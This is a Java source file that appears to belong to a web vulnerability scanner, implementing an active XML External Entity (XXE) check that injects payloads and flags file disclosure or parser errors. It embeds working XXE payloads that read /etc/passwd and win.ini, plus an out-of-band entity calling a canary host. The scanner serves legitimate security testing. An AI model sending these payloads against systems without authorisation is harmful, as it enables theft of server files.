package com.ironsuite.core.scanner;

import com.ironsuite.core.HttpRequestResponse;
import java.nio.charset.StandardCharsets;
import java.util.*;

/**
 * XML External Entity (XXE) Injection scanner.
 * Active: injects DTD entity declarations, detects file content leakage.
 * CWE-611: Improper Restriction of XML External Entity Reference.
 */
public class XxeScanCheck implements ScanCheck {

    private boolean enabled = true;

    private static final String XXE_LINUX = """
            <?xml version="1.0"?><!DOCTYPE foo [\
            <!ENTITY xxe SYSTEM "file:///etc/passwd">]>\
            <root>&xxe;</root>""";

    private static final String XXE_WINDOWS = """
            <?xml version="1.0"?><!DOCTYPE foo [\
            <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>\
            <root>&xxe;</root>""";

    private static final String XXE_OOB = """
            <?xml version="1.0"?><!DOCTYPE foo [\
            <!ENTITY xxe SYSTEM "http://xxe-canary.ironsuite.local/">]>\
            <root>&xxe;</root>""";

    private static final String XXE_PARAMETER = """
            <?xml version="1.0"?><!DOCTYPE foo [\
            <!ENTITY % xxe SYSTEM "file:///etc/passwd">\
            %xxe;]><root>test</root>""";

    private static final String[][] PAYLOADS_AND_INDICATORS = {
            {XXE_LINUX, "root:x:", "root:*:"},
            {XXE_WINDOWS, "[fonts]", "[extensions]"},
            {XXE_OOB, "xxe-canary.ironsuite.local", null},
            {XXE_PARAMETER, "root:x:", "root:*:"}
    };

    private static final String[] ERROR_INDICATORS = {
            "SYSTEM \"file:", "DOCTYPE", "entity", "parser error",
            "XML Parsing Error", "simplexml_load", "SAXParseException"
    };

    @Override public String getName() { return "XML External Entity (XXE) Injection"; }
    @Override public String getDescription() { return "Detects XXE by injecting external entity declarations into XML input"; }
    @Override public String getCweId() { return "CWE-611"; }
    @Override public boolean isEnabled() { return enabled; }
    @Override public void setEnabled(boolean e) { this.enabled = e; }

    @Override
    public List<ScanIssue> doPassiveScan(HttpRequestResponse reqResp) {
        return Collections.emptyList();
    }

    @Override
    public List<ScanIssue> doActiveScan(HttpRequestResponse baseReq, IScanCallback callback) {
        List<ScanIssue> issues = new ArrayList<>();
        if (!isXmlRequest(baseReq)) return issues;

        for (String[] entry : PAYLOADS_AND_INDICATORS) {
            if (callback.isAborted()) break;
            String payload = entry[0];
            HttpRequestResponse req = baseReq.copy();
            req.setRequestBody(payload.getBytes(StandardCharsets.UTF_8));
            HttpRequestResponse resp = callback.sendRequest(req);
            if (resp == null || resp.getResponseBody() == null) continue;

            String body = new String(resp.getResponseBody(), StandardCharsets.UTF_8);

            // Check for file content indicators
            for (int i = 1; i < entry.length; i++) {
                if (entry[i] != null && body.contains(entry[i])) {
                    issues.add(new ScanIssue("XXE — File Disclosure",
                            "XXE payload retrieved file content. Indicator: '" + entry[i] +
                                    "'. Payload: " + truncate(payload, 80),
                            baseReq.getUrl(), Severity.HIGH, Confidence.CERTAIN,
                            "Disable external entities in XML parsers. Use JSON where possible.",
                            "CWE-611", resp));
                    return issues;
                }
            }

            // Check for error-based XXE indicators
            for (String errInd : ERROR_INDICATORS) {
                if (body.toLowerCase().contains(errInd.toLowerCase())) {
                    issues.add(new ScanIssue("XXE — Error-Based Detection",
                            "XML parser error suggests XXE processing. Indicator: '" + errInd +
                                    "'. Payload: " + truncate(payload, 80),
                            baseReq.getUrl(), Severity.MEDIUM, Confidence.TENTATIVE,
                            "Disable DTD processing and external entity resolution in XML parsers.",
                            "CWE-611", resp));
                    break;
                }
            }
        }
        return issues;
    }

    private boolean isXmlRequest(HttpRequestResponse req) {
        Map<String, List<String>> headers = req.getRequestHeaders();
        List<String> ct = HttpRequestResponse.getHeaderCaseInsensitive(headers, "Content-Type");
        for (String v : ct) {
            if (v.contains("xml")) return true;
        }
        byte[] body = req.getRequestBody();
        if (body != null && body.length > 5) {
            String start = new String(body, 0, Math.min(body.length, 50), StandardCharsets.UTF_8).trim();
            if (start.startsWith("<?xml") || start.startsWith("<")) return true;
        }
        return false;
    }

    private String truncate(String s, int max) {
        return s.length() <= max ? s : s.substring(0, max) + "...";
    }
}
